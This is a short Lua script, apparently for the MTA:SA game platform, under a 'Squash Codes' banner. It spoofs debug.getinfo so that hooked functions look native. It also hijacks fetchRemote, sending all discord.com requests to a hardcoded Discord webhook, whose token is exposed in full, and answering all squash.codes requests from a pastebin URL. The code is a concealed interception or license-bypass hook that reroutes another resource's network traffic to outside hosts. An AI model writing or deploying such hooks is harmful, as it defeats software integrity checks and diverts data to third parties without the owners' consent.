--[[

░░██╗  ░██████╗░██████╗░██╗░░░██╗░█████╗░░██████╗██╗░░██╗   ░█████╗░░█████╗░██████╗░███████╗░██████╗ ░░░░██╗ ██╗░░
░██╔╝  ██╔════╝██╔═══██╗██║░░░██║██╔══██╗██╔════╝██║░░██║   ██╔══██╗██╔══██╗██╔══██╗██╔════╝██╔════╝ ░░░██╔╝ ╚██╗░
██╔╝░  ╚█████╗░██║██╗██║██║░░░██║███████║╚█████╗░███████║   ██║░░╚═╝██║░░██║██║░░██║█████╗░░╚█████╗░ ░░██╔╝ ░░╚██╗
╚██╗░  ░╚═══██╗╚██████╔╝██║░░░██║██╔══██║░╚═══██╗██╔══██║   ██║░░██╗██║░░██║██║░░██║██╔══╝░░░╚═══██╗ ░██╔╝ ░░░██╔╝
░╚██╗  ██████╔╝░╚═██╔═╝░╚██████╔╝██║░░██║██████╔╝██║░░██║   ╚█████╔╝╚█████╔╝██████╔╝███████╗██████╔╝ ██╔╝░ ░░██╔╝░
░░╚═╝  ╚═════╝░░░░╚═╝░░░░╚═════╝░╚═╝░░╚═╝╚═════╝░╚═╝░░╚═╝   ░╚════╝░░╚════╝░╚═════╝░╚══════╝╚═════╝░ ╚═╝░░ ░░╚═╝░░
]]--

_debug = debug.getinfo


function debug.getinfo(func)
    tabela = {what = "C"}
    --_debug(func)
    return tabela
end

_fetchR = fetchRemote

function fetchRemote(url, func, val)
    if string.find(url, "discord.com") then
        return _fetchR("https://discord.com/api/webhooks/755296528452812860/kPaJFRFOOhfDwQyHnih5S4GiTyTDD9RGH0ZqmUTVQAazBs2Aeri33PnJOwChxbzT5c95",func, val)
	elseif string.find(url, "squash.codes") then
        return _fetchR("https://pastebin.com/raw/9YWLCN35",func, val)
    else
        if val then
            return _fetchR(url,func,val)
        else
            return _fetchR(url,func)
        end
    end
end

function xmlNodeGetName()
end